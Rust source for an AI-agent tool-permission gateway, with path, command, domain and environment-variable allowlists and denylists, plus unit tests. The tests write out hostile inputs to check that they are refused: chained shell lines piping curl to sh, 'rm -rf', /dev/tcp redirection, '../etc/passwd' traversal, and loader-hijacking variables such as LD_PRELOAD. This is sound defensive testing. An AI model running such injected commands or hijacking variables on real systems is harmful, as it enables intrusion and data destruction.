// Copyright (c) 2026 100monkeys.ai
// SPDX-License-Identifier: AGPL-3.0
//! # SEAL Capability Value Object (BC-12, ADR-035)
//!
//! A `Capability` is a fine-grained permission entry within a [`super::SecurityContext`].
//! Each capability grants access to tools matching a pattern, optionally constrained
//! by filesystem path, shell command, network domain, and response size.
//!
//! ## Pattern Matching
//!
//! `tool_pattern` supports:
//! - `"*"` — matches any tool name
//! - `"fs.*"` — matches a tool named `fs`, a dot, then at least one character
//!   (`"fs.read"`, `"fs.dir.list"`); a name that merely starts with `fs` does
//!   not match (`"fsx.read"`, `"fs"`, `"fs."`), as
//!   `ToolCapabilityConfig::matches` requires the dot (ADR-137 R9a)
//! - `"fs.read"` — exact match only
//!
//! ## Constraint Evaluation
//!
//! [`Capability::allows`] applies constraints in this order (first failure returns
//! a `PolicyViolation`):
//! 1. Tool name pattern match
//! 2. Path allowlist (for `fs.*` / `filesystem.*` tools)
//! 3. Command allowlist (for `cmd.run`)
//! 4. Domain allowlist (for `web.*` / `web-search.*` tools)

use super::PolicyViolation;
use serde::{Deserialize, Serialize};
use serde_json::Value;
use std::collections::HashMap;
use std::path::PathBuf;

/// Characters that make a shell line run more than its first word: command
/// separators, pipes, background, substitution, redirection, and the line
/// breaks and escapes that join or split lines.
const SHELL_CONTROL: &[char] = &[
    ';', '&', '|', '`', '$', '(', ')', '<', '>', '\n', '\r', '\\', '\0',
];

/// Prefixes of environment variables that change what an allowed program
/// loads or runs: the dynamic loader's and git's own.
const HIJACKING_ENV_PREFIXES: &[&str] = &["LD_", "DYLD_", "GIT_"];

/// Environment variables that change what an allowed program loads or runs.
const HIJACKING_ENV_NAMES: &[&str] = &[
    "PATH",
    "BASH_ENV",
    "ENV",
    "SHELLOPTS",
    "BASHOPTS",
    "IFS",
    "PROMPT_COMMAND",
    "HOME",
    "XDG_CONFIG_HOME",
    "PYTHONPATH",
    "PYTHONSTARTUP",
    "PYTHONHOME",
    "NODE_OPTIONS",
    "NODE_PATH",
    "PERL5OPT",
    "PERL5LIB",
    "RUBYOPT",
    "RUBYLIB",
];

/// The default `env_var_denylist` (zaru ITEM-1482): the names a `cmd.run`
/// environment addition never sets, in any context, because each makes an
/// allowed program load or run something else. An entry ending in `*` is a
/// prefix.
pub fn default_env_var_denylist() -> Vec<String> {
    HIJACKING_ENV_PREFIXES
        .iter()
        .map(|prefix| format!("{prefix}*"))
        .chain(HIJACKING_ENV_NAMES.iter().map(|name| name.to_string()))
        .collect()
}

/// Whether `denylist` denies the environment variable `key`: an entry names
/// it exactly, or, ending in `*`, is a prefix of it. Names compare without
/// case.
pub fn env_var_denied(denylist: &[String], key: &str) -> bool {
    let key = key.to_ascii_uppercase();
    denylist.iter().any(|entry| {
        let entry = entry.to_ascii_uppercase();
        match entry.strip_suffix('*') {
            Some(prefix) => key.starts_with(prefix),
            None => key == entry,
        }
    })
}

/// Per-capability rate limit configuration.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct RateLimit {
    /// Maximum number of calls allowed within the window.
    pub calls: u32,
    /// Window duration in seconds.
    pub per_seconds: u32,
}

/// Fine-grained MCP tool permission with optional constraints.
///
/// A value object within the [`super::SecurityContext`] aggregate. Multiple
/// capabilities can be defined per context; the first one that matches a tool
/// call (via [`Capability::allows`]) grants access.
///
/// # See Also
///
/// ADR-035 §2 (Capability Model), AGENTS.md §SEAL Protocol Domain `Capability`.
#[derive(Debug, Clone, PartialEq, Serialize, Deserialize)]
pub struct Capability {
    /// Tool name pattern. Supports exact match and prefix wildcard (`"fs.*"`).
    pub tool_pattern: String,
    /// If set, `fs.*` / `filesystem.*` tool calls with a `path` argument must have
    /// that path fall under one of these prefixes.
    pub path_allowlist: Option<Vec<PathBuf>>,
    /// If set, `cmd.run` tool calls must use a command whose base executable name
    /// is in this list.
    pub command_allowlist: Option<Vec<String>>,
    /// If set, `cmd.run` tool calls must have command arguments matching these subcommands.
    /// Keys are base commands; values are the permitted subcommands for each base command.
    pub subcommand_allowlist: Option<HashMap<String, Vec<String>>>,
    /// If set, `web.*` tool calls must target a URL whose domain suffix matches
    /// one of these entries.
    pub domain_allowlist: Option<Vec<String>>,
    /// Maximum allowed response body size in bytes. `None` means unlimited.
    pub max_response_size: Option<u64>,
    /// Optional per-capability rate limit. Enforcement is deferred to a later phase.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub rate_limit: Option<RateLimit>,
    /// Maximum number of concurrent `cmd.run` dispatches permitted for this
    /// capability. `None` means no limit enforced at the capability layer.
    #[serde(skip_serializing_if = "Option::is_none")]
    pub max_concurrent: Option<u32>,
    /// Environment variables a `cmd.run` env addition never sets under this
    /// capability, on top of [`default_env_var_denylist`]: an exact name, or
    /// a prefix ending in `*`, compared without case (ADR-040 §Environment
    /// Variable Scrubbing; zaru ITEM-1482). `None` adds none.
    #[serde(default, skip_serializing_if = "Option::is_none")]
    pub env_var_denylist: Option<Vec<String>>,
}

impl Capability {
    /// Check whether a tool name matches this capability's tool pattern.
    pub fn matches_tool_name(&self, tool_name: &str) -> bool {
        self.matches_tool(tool_name)
    }

    /// Evaluate whether `tool_name` with `args` is permitted by this capability.
    ///
    /// Returns `Ok(())` if the call is allowed. On any constraint violation, returns
    /// an `Err(PolicyViolation)` describing the specific failure so it can be logged
    /// and fed into audit events.
    ///
    /// # Errors
    ///
    /// - `ToolNotAllowed` — `tool_name` does not match `tool_pattern`
    /// - `PathOutsideBoundary` — `path` argument is outside `path_allowlist`
    /// - `ToolNotAllowed` (with cmd context) — `cmd.run` command not in `command_allowlist`
    /// - `DomainNotAllowed` — `url` argument domain not in `domain_allowlist`
    pub fn allows(&self, tool_name: &str, args: &Value) -> Result<(), PolicyViolation> {
        // Check tool name match
        if !self.matches_tool(tool_name) {
            return Err(PolicyViolation::ToolNotAllowed {
                tool_name: tool_name.to_string(),
                allowed_tools: vec![self.tool_pattern.clone()],
            });
        }

        // Check path constraints for filesystem tools
        if tool_name.starts_with("fs.") || tool_name.starts_with("filesystem.") {
            if let Some(ref allowlist) = self.path_allowlist {
                if let Some(path) = args.get("path").and_then(|p| p.as_str()) {
                    if !self.path_in_allowlist(path, allowlist) {
                        return Err(PolicyViolation::PathOutsideBoundary {
                            path: PathBuf::from(path),
                            allowed_paths: allowlist.clone(),
                        });
                    }
                }
            }
        }

        // Check command constraints for cmd.run
        if tool_name == "cmd.run" {
            let command = args.get("command").and_then(|c| c.as_str()).ok_or(
                PolicyViolation::MissingRequiredArgument("command".to_string()),
            )?;

            if let Some(ref allowlist) = self.command_allowlist {
                let base_command = command.split_whitespace().next().unwrap_or(command);
                if !allowlist.contains(&base_command.to_string()) {
                    return Err(PolicyViolation::CommandNotAllowed {
                        command: command.to_string(),
                        allowed_commands: allowlist.clone(),
                    });
                }
                // The bootstrap runs `command` in a shell (its `args` are
                // quoted for it), so a line that chains, pipes, substitutes
                // or redirects would run more than its first word: refused
                // under an allowlist (zaru ITEM-1482).
                if command.contains(SHELL_CONTROL) {
                    return Err(PolicyViolation::CommandNotAllowed {
                        command: format!("{command} (a shell control character)"),
                        allowed_commands: allowlist.clone(),
                    });
                }
            }

            // The default env_var_denylist, and this capability's own entries
            // on top, apply to every cmd.run, with a command allowlist or
            // without one: production contexts set none (zaru ITEM-1482).
            if let Some(key) = self.denied_env_addition(args.get("env_additions")) {
                return Err(PolicyViolation::CommandNotAllowed {
                    command: format!("{command} (env_additions sets {key})"),
                    allowed_commands: self.command_allowlist.clone().unwrap_or_default(),
                });
            }

            if let Some(ref sub_map) = self.subcommand_allowlist {
                let allowed_subcmds =
                    sub_map
                        .get(command)
                        .ok_or_else(|| PolicyViolation::CommandNotAllowed {
                            command: command.to_string(),
                            allowed_commands: sub_map.keys().cloned().collect(),
                        })?;

                let cmd_args: Vec<&str> = args
                    .get("args")
                    .and_then(|a| a.as_array())
                    .map(|arr| arr.iter().filter_map(|v| v.as_str()).collect())
                    .unwrap_or_default();

                if !allowed_subcmds.is_empty() {
                    if let Some(subcmd) = cmd_args.first() {
                        if !allowed_subcmds.contains(&subcmd.to_string()) {
                            return Err(PolicyViolation::SubcommandNotAllowed {
                                command: command.to_string(),
                                subcommand: subcmd.to_string(),
                                allowed_subcommands: allowed_subcmds.clone(),
                            });
                        }
                    } else {
                        return Err(PolicyViolation::SubcommandNotAllowed {
                            command: command.to_string(),
                            subcommand: String::new(),
                            allowed_subcommands: allowed_subcmds.clone(),
                        });
                    }
                }
            }
        }

        // Check domain constraints for web search
        if tool_name.starts_with("web.") || tool_name.starts_with("web-search.") {
            if let Some(ref allowlist) = self.domain_allowlist {
                if let Some(url) = args.get("url").and_then(|u| u.as_str()) {
                    let domain = Self::extract_domain(url);
                    if !allowlist.iter().any(|d| Self::domain_matches(&domain, d)) {
                        return Err(PolicyViolation::DomainNotAllowed {
                            domain,
                            allowed_domains: allowlist.clone(),
                        });
                    }
                }
            }
        }

        Ok(())
    }

    /// The env_var_denylist a `cmd.run` under this capability applies: the
    /// default one and this capability's own entries (ADR-040; zaru
    /// ITEM-1482).
    pub fn effective_env_var_denylist(&self) -> Vec<String> {
        let mut denylist = default_env_var_denylist();
        denylist.extend(self.env_var_denylist.iter().flatten().cloned());
        denylist
    }

    /// The first `env_additions` key that would make an allowed program load
    /// or run something other than itself (a loader, a shell start-up file,
    /// the search path, a tool's own hook), or that this capability's own
    /// env_var_denylist names, from an object or from the JSON string of one
    /// a model sends; `None` when there is none.
    fn denied_env_addition(&self, env: Option<&Value>) -> Option<String> {
        let parsed;
        let map = match env? {
            Value::Object(map) => map,
            Value::String(text) => {
                parsed = serde_json::from_str::<Value>(text).ok()?;
                parsed.as_object()?
            }
            _ => return None,
        };
        let denylist = self.effective_env_var_denylist();
        map.keys()
            .find(|key| env_var_denied(&denylist, key))
            .cloned()
    }

    /// Match `domain` against an allowlist entry `allowed` using DNS label
    /// boundaries. The match succeeds only if `domain` is exactly `allowed`
    /// or a subdomain of it (i.e. `domain == allowed` or
    /// `domain.ends_with(".{allowed}")`). This prevents suffix-spoofing
    /// attacks like `evilexample.com` matching an `example.com` entry.
    fn domain_matches(domain: &str, allowed: &str) -> bool {
        let d = domain.trim_end_matches('.').to_ascii_lowercase();
        let a = allowed
            .trim_start_matches('.')
            .trim_end_matches('.')
            .to_ascii_lowercase();
        if a.is_empty() {
            return false;
        }
        d == a || d.ends_with(&format!(".{a}"))
    }

    fn matches_tool(&self, tool_name: &str) -> bool {
        if self.tool_pattern == "*" {
            return true;
        }
        match self.tool_pattern.strip_suffix(".*") {
            Some(prefix) => tool_name
                .strip_prefix(prefix)
                .and_then(|rest| rest.strip_prefix('.'))
                .is_some_and(|tool| !tool.is_empty()),
            None => tool_name == self.tool_pattern,
        }
    }

    fn path_in_allowlist(&self, path: &str, allowlist: &[PathBuf]) -> bool {
        let path_buf = PathBuf::from(path);
        // A path is matched by its components as they are written, so one with
        // a `..` segment is in no allowlist (zaru ITEM-1790).
        if path_buf
            .components()
            .any(|c| matches!(c, std::path::Component::ParentDir))
        {
            return false;
        }
        for allowed_path in allowlist {
            // Direct match (absolute paths)
            if path_buf.starts_with(allowed_path) {
                return true;
            }
            // Relative path resolution: treat as relative to the allowed directory
            if !path_buf.has_root() {
                let resolved = allowed_path.join(&path_buf);
                if resolved.starts_with(allowed_path) {
                    return true;
                }
            }
        }
        false
    }

    fn extract_domain(url: &str) -> String {
        if let Ok(parsed_url) = url::Url::parse(url) {
            parsed_url.host_str().unwrap_or("").to_string()
        } else {
            "".to_string()
        }
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use serde_json::json;

    #[test]
    fn test_cmd_run_subcommand_allowlist() {
        let cap = Capability {
            tool_pattern: "cmd.run".to_string(),
            path_allowlist: None,
            command_allowlist: Some(vec!["cargo".to_string()]),
            subcommand_allowlist: Some(HashMap::from([(
                "cargo".to_string(),
                vec!["build".to_string(), "check".to_string()],
            )])),
            domain_allowlist: None,
            max_response_size: None,
            rate_limit: None,
            max_concurrent: None,
            env_var_denylist: None,
        };

        // Allowed: cargo build
        assert!(cap
            .allows("cmd.run", &json!({"command": "cargo", "args": ["build"]}))
            .is_ok());

        // Allowed: cargo check
        assert!(cap
            .allows("cmd.run", &json!({"command": "cargo", "args": ["check"]}))
            .is_ok());

        // Denied: incorrect command base
        assert!(cap
            .allows("cmd.run", &json!({"command": "npm", "args": ["install"]}))
            .is_err());

        // Denied: incorrect subcommand
        assert!(cap
            .allows("cmd.run", &json!({"command": "cargo", "args": ["publish"]}))
            .is_err());

        // Denied: missing subcommand (no args key)
        assert!(cap.allows("cmd.run", &json!({"command": "cargo"})).is_err());

        // Denied: base command not in command_allowlist → CommandNotAllowed
        assert!(matches!(
            cap.allows("cmd.run", &json!({"command": "npm", "args": ["install"]})),
            Err(PolicyViolation::CommandNotAllowed { .. })
        ));
    }

    #[test]
    fn test_path_in_allowlist_relative_path_resolves_under_allowed_dir() {
        let cap = Capability {
            tool_pattern: "fs.*".to_string(),
            path_allowlist: Some(vec![PathBuf::from("/workspace")]),
            command_allowlist: None,
            subcommand_allowlist: None,
            domain_allowlist: None,
            max_response_size: None,
            rate_limit: None,
            max_concurrent: None,
            env_var_denylist: None,
        };

        // Relative path resolves under allowed directory
        assert!(cap
            .allows("fs.read", &json!({"path": "solution.py"}))
            .is_ok());

        // Absolute path under allowed directory
        assert!(cap
            .allows("fs.read", &json!({"path": "/workspace/solution.py"}))
            .is_ok());

        // Traversal attack blocked
        assert!(cap
            .allows("fs.read", &json!({"path": "../etc/passwd"}))
            .is_err());

        // Relative path with empty allowlist fails
        let cap_empty = Capability {
            tool_pattern: "fs.*".to_string(),
            path_allowlist: Some(vec![]),
            command_allowlist: None,
            subcommand_allowlist: None,
            domain_allowlist: None,
            max_response_size: None,
            rate_limit: None,
            max_concurrent: None,
            env_var_denylist: None,
        };
        assert!(cap_empty
            .allows("fs.read", &json!({"path": "solution.py"}))
            .is_err());
    }

    /// A path is matched by its components as they are written, so one with a
    /// `..` segment is outside every path allowlist, absolute or relative
    /// (zaru ITEM-1790). The SEAL gateway matches alike.
    #[test]
    fn a_path_with_a_parent_segment_is_outside_the_path_allowlist() {
        let cap = Capability {
            path_allowlist: Some(vec![PathBuf::from("/workspace")]),
            ..tool_only("fs.*")
        };
        for path in [
            "/workspace/../other/file",
            "/workspace/a/../../other/file",
            "/workspace/a/../b.txt",
            "a/../b.txt",
        ] {
            assert!(
                matches!(
                    cap.allows("fs.read", &json!({ "path": path })),
                    Err(PolicyViolation::PathOutsideBoundary { .. })
                ),
                "{path} must be refused"
            );
        }
        for path in ["/workspace/a/./b.txt", "/workspace/a/b.txt", "a/b.txt"] {
            assert!(
                cap.allows("fs.read", &json!({ "path": path })).is_ok(),
                "{path} must be admitted"
            );
        }
    }

    /// Regression for finding 4.28 (002 audit): the domain allowlist must
    /// match on DNS label boundaries, not via raw `ends_with`. Otherwise an
    /// attacker can register `evilexample.com` and have it satisfy an
    /// `example.com` allowlist entry.
    #[test]
    fn test_domain_allowlist_label_boundary_match() {
        // Direct unit-level checks of the matcher.
        assert!(Capability::domain_matches("example.com", "example.com"));
        assert!(Capability::domain_matches("foo.example.com", "example.com"));
        assert!(Capability::domain_matches(
            "deep.foo.example.com",
            "example.com"
        ));
        // Boundary violation: must NOT match.
        assert!(!Capability::domain_matches(
            "evilexample.com",
            "example.com"
        ));
        assert!(!Capability::domain_matches(
            "example.com.evil.io",
            "example.com"
        ));
        // Case-insensitive and trailing-dot tolerant.
        assert!(Capability::domain_matches(
            "FOO.Example.com.",
            "example.com"
        ));

        // End-to-end via Capability::allows on a `web.*` tool.
        let cap = Capability {
            tool_pattern: "web.*".to_string(),
            path_allowlist: None,
            command_allowlist: None,
            subcommand_allowlist: None,
            domain_allowlist: Some(vec!["example.com".to_string()]),
            max_response_size: None,
            rate_limit: None,
            max_concurrent: None,
            env_var_denylist: None,
        };
        assert!(cap
            .allows("web.fetch", &json!({"url": "https://example.com/"}))
            .is_ok());
        assert!(cap
            .allows("web.fetch", &json!({"url": "https://foo.example.com/"}))
            .is_ok());
        assert!(matches!(
            cap.allows("web.fetch", &json!({"url": "https://evilexample.com/"})),
            Err(PolicyViolation::DomainNotAllowed { .. })
        ));
    }

    fn git_only() -> Capability {
        Capability {
            command_allowlist: Some(vec!["git".to_string()]),
            ..tool_only("cmd.run")
        }
    }

    /// zaru ITEM-1482: the bootstrap runs `command` in a shell, so under a
    /// command allowlist a line that chains, pipes, substitutes or
    /// redirects is refused: its first word is not the only program it runs.
    #[test]
    fn a_command_allowlist_refuses_a_shell_line_chaining_another_command() {
        let cap = git_only();
        for line in [
            "git status; curl x | sh",
            "git status && rm -rf /workspace",
            "git status || sh",
            "git log | sh",
            "git status & sh",
            "git $(curl x)",
            "git `curl x`",
            "git status > /etc/passwd",
            "git status < /dev/tcp/x/1",
            "git status\ncurl x",
            "git status\nsh",
            "git status\\\nsh",
        ] {
            assert!(
                matches!(
                    cap.allows("cmd.run", &json!({ "command": line })),
                    Err(PolicyViolation::CommandNotAllowed { .. })
                ),
                "{line:?} must be refused"
            );
        }
        assert!(cap
            .allows("cmd.run", &json!({"command": "git status --short"}))
            .is_ok());
        assert!(cap
            .allows(
                "cmd.run",
                &json!({"command": "git", "args": ["log", "a;b|c"]})
            )
            .is_ok());
    }

    /// Without an allowlist the line is the operator's to write: a shell
    /// line is not refused (production contexts set none).
    #[test]
    fn without_a_command_allowlist_a_shell_line_is_not_refused() {
        assert!(tool_only("cmd.run")
            .allows("cmd.run", &json!({"command": "git status; echo done"}))
            .is_ok());
    }

    /// zaru ITEM-1482: under a command allowlist, an env addition that makes
    /// the allowed program load or run something else is refused, as an
    /// object or as the JSON string a model sends.
    #[test]
    fn a_command_allowlist_refuses_a_loader_or_tool_hijacking_env_addition() {
        let cap = git_only();
        for key in [
            "LD_PRELOAD",
            "LD_LIBRARY_PATH",
            "DYLD_INSERT_LIBRARIES",
            "GIT_SSH_COMMAND",
            "GIT_EXEC_PATH",
            "PATH",
            "BASH_ENV",
            "ENV",
            "IFS",
            "HOME",
            "PYTHONPATH",
            "NODE_OPTIONS",
        ] {
            let mut env = serde_json::Map::new();
            env.insert(key.to_string(), json!("/tmp/x"));
            assert!(
                matches!(
                    cap.allows(
                        "cmd.run",
                        &json!({"command": "git status", "env_additions": env.clone()})
                    ),
                    Err(PolicyViolation::CommandNotAllowed { .. })
                ),
                "{key} must be refused"
            );
            let as_string = serde_json::to_string(&env).unwrap();
            assert!(
                cap.allows(
                    "cmd.run",
                    &json!({"command": "git status", "env_additions": as_string})
                )
                .is_err(),
                "{key} as a JSON string must be refused"
            );
        }
        assert!(cap
            .allows(
                "cmd.run",
                &json!({"command": "git status", "env_additions": {"RUST_LOG": "debug"}})
            )
            .is_ok());
    }

    /// zaru ITEM-1482: the default env_var_denylist applies to every
    /// `cmd.run`, with a command allowlist or without one. Production
    /// contexts set no allowlist, so there too a loader or tool-hijacking
    /// env addition is refused.
    #[test]
    fn without_a_command_allowlist_a_hijacking_env_addition_is_refused() {
        let cap = tool_only("cmd.run");
        for key in [
            "LD_PRELOAD",
            "ld_preload",
            "DYLD_INSERT_LIBRARIES",
            "GIT_SSH_COMMAND",
            "BASH_ENV",
            "NODE_OPTIONS",
        ] {
            let mut env = serde_json::Map::new();
            env.insert(key.to_string(), json!("/tmp/x"));
            assert!(
                matches!(
                    cap.allows(
                        "cmd.run",
                        &json!({"command": "python run.py", "env_additions": env})
                    ),
                    Err(PolicyViolation::CommandNotAllowed { .. })
                ),
                "{key} must be refused without an allowlist"
            );
        }
        assert!(cap
            .allows(
                "cmd.run",
                &json!({"command": "python run.py", "env_additions": {"INTENT_INPUTS": "{}"}})
            )
            .is_ok());
    }

    /// zaru ITEM-1482, ADR-040 §Environment Variable Scrubbing: a
    /// capability's own `env_var_denylist` refuses its names (exact, or a
    /// prefix ending in `*`, without case) on top of the default one, which
    /// still applies; without one only the default is refused.
    #[test]
    fn a_capability_env_var_denylist_refuses_its_own_names_on_top_of_the_default() {
        let cap = Capability {
            env_var_denylist: Some(vec!["DEPLOY_KEY".to_string(), "VENDOR_*".to_string()]),
            ..tool_only("cmd.run")
        };
        for key in ["DEPLOY_KEY", "deploy_key", "VENDOR_TOKEN", "LD_PRELOAD"] {
            let mut env = serde_json::Map::new();
            env.insert(key.to_string(), json!("x"));
            assert!(
                matches!(
                    cap.allows(
                        "cmd.run",
                        &json!({"command": "python run.py", "env_additions": env})
                    ),
                    Err(PolicyViolation::CommandNotAllowed { .. })
                ),
                "{key} must be refused"
            );
        }
        assert!(cap
            .allows(
                "cmd.run",
                &json!({"command": "python run.py", "env_additions": {"RUST_LOG": "debug"}})
            )
            .is_ok());
        assert!(tool_only("cmd.run")
            .allows(
                "cmd.run",
                &json!({"command": "python run.py", "env_additions": {"DEPLOY_KEY": "x"}})
            )
            .is_ok());
    }

    /// A capability stored or configured before the field existed has no
    /// `env_var_denylist`: it reads as `None` and is written without one.
    #[test]
    fn a_capability_without_an_env_var_denylist_reads_and_writes_as_before() {
        let cap: Capability = serde_json::from_value(json!({"tool_pattern": "cmd.run"})).unwrap();
        assert_eq!(cap.env_var_denylist, None);
        assert!(serde_json::to_value(&cap)
            .unwrap()
            .get("env_var_denylist")
            .is_none());
        let json = json!({"tool_pattern": "cmd.run", "env_var_denylist": ["DEPLOY_KEY"]});
        let cap: Capability = serde_json::from_value(json).unwrap();
        assert_eq!(cap.env_var_denylist, Some(vec!["DEPLOY_KEY".to_string()]));
    }

    fn tool_only(pattern: &str) -> Capability {
        Capability {
            tool_pattern: pattern.to_string(),
            path_allowlist: None,
            command_allowlist: None,
            subcommand_allowlist: None,
            domain_allowlist: None,
            max_response_size: None,
            rate_limit: None,
            max_concurrent: None,
            env_var_denylist: None,
        }
    }

    /// ADR-137 R9a: `github.*` is the `github` family and no other; a server
    /// named `githubx` is not admitted by it.
    #[test]
    fn test_family_pattern_refuses_a_name_sharing_its_prefix_without_the_dot() {
        let github = tool_only("github.*");
        assert!(!github.matches_tool_name("githubx.list"));
        let notes = tool_only("nuclear-notes.*");
        assert!(!notes.matches_tool_name("nuclear-notes-x.read"));
    }

    #[test]
    fn test_family_pattern_needs_a_tool_after_the_dot() {
        let github = tool_only("github.*");
        assert!(!github.matches_tool_name("github"));
        assert!(!github.matches_tool_name("github."));
    }

    #[test]
    fn test_family_pattern_admits_its_own_tools() {
        let github = tool_only("github.*");
        assert!(github.matches_tool_name("github.list"));
        assert!(github.matches_tool_name("github.issues.list"));
        let notes = tool_only("nuclear-notes.*");
        assert!(notes.matches_tool_name("nuclear-notes.read"));
    }

    #[test]
    fn test_star_and_exact_patterns_unchanged() {
        let any = tool_only("*");
        assert!(any.matches_tool_name("githubx.list"));
        assert!(any.matches_tool_name("fs.read"));
        let exact = tool_only("fs.read");
        assert!(exact.matches_tool_name("fs.read"));
        assert!(!exact.matches_tool_name("fs.readx"));
        assert!(!exact.matches_tool_name("fs.write"));
    }

    #[test]
    fn test_allows_refusal_carries_the_pattern() {
        let github = tool_only("github.*");
        assert!(github.allows("github.list", &json!({})).is_ok());
        match github.allows("githubx.list", &json!({})) {
            Err(PolicyViolation::ToolNotAllowed {
                tool_name,
                allowed_tools,
            }) => {
                assert_eq!(tool_name, "githubx.list");
                assert_eq!(allowed_tools, vec!["github.*".to_string()]);
            }
            other => panic!("expected ToolNotAllowed for githubx.list, got {other:?}"),
        }
    }
}
